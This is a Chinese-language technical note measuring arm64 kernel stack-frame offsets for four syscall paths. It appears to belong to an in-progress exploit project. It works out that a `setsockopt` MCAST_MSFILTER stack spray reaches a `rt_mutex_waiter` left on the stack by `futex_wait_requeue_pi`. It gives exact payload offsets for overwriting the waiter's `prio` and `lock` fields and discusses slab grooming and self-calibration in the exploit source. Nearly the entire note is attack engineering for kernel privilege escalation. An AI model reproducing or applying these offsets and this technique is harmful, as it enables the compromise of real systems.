# 四个 syscall 的栈帧几何（本机实测，非推算）

全部来自 `build/kout-arm64/vmlinux` 的 objdump，基准是
`SyS_<name>` 入口时的 SP = **E**。数值是“该结构体在 E 之下多少字节”。

重编内核后必须重算：`scripts/measure-carriers.sh`。

---

## 1. `rt_mutex_waiter`（要打的目标）

| 项 | 深度 |
|---|---|
| `futex_wait_requeue_pi` 自己的帧 | `0x1c0` |
| `rt_waiter` 在该帧内 `sp+0x160` | → 相对该帧 **0x60** |
| `do_futex` 帧 | `0x120` |
| `SyS_futex` 帧 | `0x80` |
| **`rt_waiter` 在 E-下的位置** | **E-0x200** |
| **`rt_waiter.prio`（0x50）** | **E-0x250** |

```
0x80 (SyS_futex) + 0x120 (do_futex) + (0x1c0 - 0x160) = 0x200
```

## 2. MCAST 载体（真正的写原语载体）

调用链**不是** `sock_common_setsockopt`（那条路是 `sock_setsockopt`，
处理 SOL_SOCKET），实际是：

```
SyS_setsockopt (0x50)
  └─ blr [proto_ops+104]  →  udp_setsockopt (0x10)
       └─ ip_setsockopt (0x30)
            └─ do_ip_setsockopt (0x180)
                 └─ MCAST_MSFILTER: copy_from_user(sp+0x70, optval, 0x108)
```

| 项 | 值 |
|---|---|
| 链上帧合计 | `0x50+0x10+0x30+0x180 = 0x210` |
| 拷贝目的地址深度 | `0x70 + 0x30 = 0xa0` |
| **payload 覆盖** | **E-0x170 … E-0x278**（264 字节） |

**结论：`rt_waiter`(E-0x200) 与 `rt_waiter.prio`(E-0x250) 都落在 payload 窗口内。**
所以 `setsockopt(SOL_IP=0, MCAST_MSFILTER=48, buf, 0x108)` 能直接盖到 waiter 上。

> ⚠️ 参考实现用的是 optname **43**（`MCAST_BLOCK_SOURCE`），
> 那条路只 `copy_from_user` 一个 `struct group_source_req`（同样 0x108，
> 但 V4/V6 分支不同）。本机实测两者都返回 `EADDRNOTAVAIL` 且都到了拷贝点，
> 但 **48 (`MCAST_MSFILTER`)** 的 0x108 拷贝是**无条件**的，更可控。
>
> 另外：`MCAST_MSFILTER` 在本机会先 `memdup_user` 一次再二次拷贝到栈，
> 即多了 264 字节的堆分配 —— 对 exploit 有影响（slab 噪声），需要计入 groom。

## 3. poll / pselect 载体（只用于几何试探，不作写原语）

| 载体 | 帧 | 拷贝目的 | payload 覆盖 |
|---|---|---|---|
| `do_sys_poll` | `SyS_poll 0x50` + `0x420` | `sp+0xa8` | **E-0x3c8** 起，30×8=240 字节 → E-0x3c8…E-0x2d8 |
| `core_sys_select` | — | — | 参考值 E-0x1a8 |

poll 的 payload 窗口 `E-0x3c8…E-0x2d8` **够不到** `rt_waiter`(E-0x200)，
所以 **poll 只能用来校准/试探，不能当写原语**。这也解释了
`work/logs/geom14.log` 里 0x00–0x98 全 MISS：不是探针有 bug，是这个载体
根本到不了那么深。

## 4. recvmsg

| 载体 | payload 覆盖 |
|---|---|
| `___sys_recvmsg` | E-0x270 起（参考值） |

---

## 对 exploit 的直接含义

1. **写原语用 MCAST (optname 48)，不要用 poll。**
2. 盖章偏移 = `0x250 - 0x170 = 0xE0`：payload 第 0xE0 字节正好落在
   `rt_waiter.prio`。即 `payload[0xE0] = prio`。
   同理 `rt_waiter.lock`(E-0x1c8) 落在 payload 的 `0x58`。
3. 这两个数是**编译器的产物**，真机上必然不同 —— 所以
   `exploit/src/geom.c` 的自校准逻辑仍然必要，只是它现在应该
   **以 MCAST 为载体**，而不是 poll。
